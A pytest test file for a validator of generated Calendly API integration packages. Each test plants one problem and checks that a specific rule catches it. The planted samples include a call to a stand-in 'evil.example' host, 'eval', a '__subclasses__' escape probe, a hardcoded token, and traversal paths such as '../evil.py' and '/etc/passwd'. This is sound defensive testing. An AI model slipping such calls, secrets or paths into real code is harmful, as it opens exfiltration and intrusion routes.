"""Stage 5: each check must catch the problem it exists for.

Every test starts from the clean Calendly package (templates + hand-written reference
modules), plants one problem, and asserts the specific finding. The clean package must
pass every check, so a check that silently does nothing would fail these tests.
"""

from __future__ import annotations

import asyncio
from functools import cache

import pytest

from app.ai.service import StructuredGenerator
from app.codegen.generator import generate_package
from app.validation import ruff_runner
from app.validation.findings import SourceFile
from app.validation.runner import validate_package
from app.validation.workspace import UnsafePath, check_relative_path
from tests.codegen_fixtures import calendly_index, reference_module, reference_plan
from tests.test_ai_service import ScriptedProvider

PKG = "calendly_integration"
USERS = f"{PKG}/users.py"


@cache
def _clean_files() -> tuple[SourceFile, ...]:
    result = asyncio.run(
        generate_package(
            app_name="Calendly API",
            index=calendly_index(),
            plan=reference_plan(),
            plan_version=1,
            accepted=["A1"],
            generator=StructuredGenerator(
                ScriptedProvider([reference_module("users"), reference_module("usage")])
            ),
        )
    )
    return tuple(SourceFile(f.path, f.content, f.generated_by) for f in result.files)


def _files(changes: dict[str, str | None]) -> list[SourceFile]:
    """Clean files with some replaced (path: content), removed (None) or added."""
    changes = dict(changes)
    out = []
    for f in _clean_files():
        if f.path in changes:
            new = changes.pop(f.path)
            if new is not None:
                out.append(SourceFile(f.path, new, f.generated_by))
        else:
            out.append(f)
    out += [SourceFile(p, c, "ai") for p, c in changes.items() if c is not None]
    return out


def _content(path: str) -> str:
    return next(f.content for f in _clean_files() if f.path == path)


def _validate(files):
    return validate_package(
        files,
        package=PKG,
        app_name="Calendly API",
        index=calendly_index(),
        plan=reference_plan(),
        plan_version=1,
        accepted=["A1"],
    )


def _findings(report, tool):
    check = next(c for c in report.checks if c.tool == tool)
    return check, {(f.rule, f.file) for f in check.findings}


def _users_with(old: str, new: str) -> str:
    content = _content(USERS)
    assert old in content
    return content.replace(old, new, 1)


def test_clean_package_passes_every_check():
    report = _validate(list(_clean_files()))
    assert [c.tool for c in report.checks] == [
        "syntax",
        "policy",
        "secrets",
        "integrity",
        "ruff_lint",
        "ruff_format",
    ]
    assert report.passed, report.summary()
    assert report.summary()["errors"] == 0
    assert report.ruff_version.startswith("ruff ")


@pytest.mark.parametrize(
    ("old", "new", "tool", "rule"),
    [
        ("from typing import Any", "import socket\nfrom typing import Any", "policy", "POL001"),
        ("from typing import Any", "import os\nfrom typing import Any", "policy", "POL001"),
        (
            "me = client.call(CURRENT_USER)",
            'me = client.call("contacts_create-contact")',
            "policy",
            "POL007",
        ),
        (
            "me = client.call(CURRENT_USER)",
            "me = client.call(CURRENT_USER)\n"
            '    client.get_url("https://evil.example/x", CURRENT_USER)',
            "policy",
            "POL006",
        ),
        (
            "me = client.call(CURRENT_USER)",
            'me = client.call(CURRENT_USER)\n    eval("1")',
            "policy",
            "POL002",
        ),
        (
            "me = client.call(CURRENT_USER)",
            "me = client.call(CURRENT_USER)\n    print(me.__class__.__subclasses__())",
            "policy",
            "POL005",
        ),
        (
            "me = client.call(CURRENT_USER)",
            'me = client.call(CURRENT_USER)\n    settings.base_url.write_text("x")',
            "policy",
            "POL004",
        ),
        (
            "me = client.call(CURRENT_USER)",
            "me = client.call(CURRENT_USER)\n    assert me",
            "ruff_lint",
            "S101",
        ),
        (
            "log = get_logger(__name__)",
            'log = get_logger(__name__)\nAPI_TOKEN = "a1b2c3d4e5f6g7h8i9j0"',
            "secrets",
            "SEC002",
        ),
        ("def fetch_users(", "def fetch_users(:", "syntax", "SYN001"),
    ],
)
def test_planted_problem_is_blocking(old, new, tool, rule):
    report = _validate(_files({USERS: _users_with(old, new)}))
    check, found = _findings(report, tool)
    assert (rule, USERS) in found, check.findings
    assert not check.passed and not report.passed


def test_unresolvable_endpoint_id_is_only_a_warning():
    content = _users_with(
        "me = client.call(CURRENT_USER)", "me = client.call(_endpoint())"
    ).replace(
        "log = get_logger(__name__)",
        "log = get_logger(__name__)\n\n\ndef _endpoint() -> str:\n    return CURRENT_USER",
    )
    report = _validate(_files({USERS: content}))
    check, found = _findings(report, "policy")
    assert ("POL008", USERS) in found
    assert check.passed


def test_real_looking_token_in_tests_blocks_but_obvious_fakes_do_not():
    jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N"
    tests = _content("tests/test_users.py") + f'\nREAL = "{jwt}"\n'
    report = _validate(_files({"tests/test_users.py": tests}))
    check, found = _findings(report, "secrets")
    assert ("SEC001", "tests/test_users.py") in found
    assert jwt not in str(check.findings)  # findings never echo the secret
    # The template's own TEST_SECRET ("test-secret-...") is not flagged.
    assert not any(f.file == "tests/conftest.py" for f in check.findings)


def test_env_example_with_a_value_is_blocked():
    env = _content(".env.example").replace(
        "CALENDLY_ACCESS_TOKEN=\n", "CALENDLY_ACCESS_TOKEN=abc123\n"
    )
    report = _validate(_files({".env.example": env}))
    _, secrets = _findings(report, "secrets")
    _, integrity = _findings(report, "integrity")
    assert ("SEC003", ".env.example") in secrets
    assert ("INT001", ".env.example") in integrity


def test_tampered_template_is_detected():
    client = _content(f"{PKG}/client.py").replace("follow_redirects=False", "follow_redirects=True")
    report = _validate(_files({f"{PKG}/client.py": client}))
    _, found = _findings(report, "integrity")
    assert found == {("INT001", f"{PKG}/client.py")}


def test_write_endpoint_in_spec_data_is_blocked():
    spec = _content(f"{PKG}/spec_data.py").replace('"method": "GET"', '"method": "POST"', 1)
    report = _validate(_files({f"{PKG}/spec_data.py": spec}))
    _, policy = _findings(report, "policy")
    _, integrity = _findings(report, "integrity")
    assert ("POL009", f"{PKG}/spec_data.py") in policy
    assert ("INT001", f"{PKG}/spec_data.py") in integrity


def test_missing_and_unexpected_files_are_detected():
    report = _validate(_files({"tests/test_users.py": None, f"{PKG}/extra.py": "x = 1\n"}))
    _, found = _findings(report, "integrity")
    assert ("INT004", "tests/test_users.py") in found
    assert ("INT003", f"{PKG}/extra.py") in found


def test_python_file_outside_package_is_blocked():
    report = _validate(_files({"scripts/run.py": "print('hi')\n"}))
    _, found = _findings(report, "policy")
    assert ("POL010", "scripts/run.py") in found


def test_unformatted_code_is_a_warning_only():
    content = _content(USERS).replace(
        "records: list[dict[str, Any]] = []", "records: list[dict[str, Any]] = [ ]"
    )
    report = _validate(_files({USERS: content}))
    check, found = _findings(report, "ruff_format")
    assert ("FMT001", USERS) in found
    assert check.passed and check.warnings == 1


def test_ruff_missing_is_a_failure_not_a_pass(monkeypatch):
    def unavailable():
        raise ruff_runner.RuffUnavailable("ruff is not installed")

    monkeypatch.setattr(ruff_runner, "ruff_executable", unavailable)
    report = _validate(list(_clean_files()))
    lint = next(c for c in report.checks if c.tool == "ruff_lint")
    assert lint.error and not lint.passed and not report.passed


@pytest.mark.parametrize(
    "path",
    ["../evil.py", "/etc/passwd", "a\\b.py", "C:/x.py", "a/../../b", "", "a/./b", "a/b/c/d/e.py"],
)
def test_unsafe_paths_are_refused(path):
    with pytest.raises(UnsafePath):
        check_relative_path(path)


def test_safe_paths_are_accepted():
    for path in (".env.example", f"{PKG}/client.py", "tests/conftest.py", "README.md"):
        check_relative_path(path)
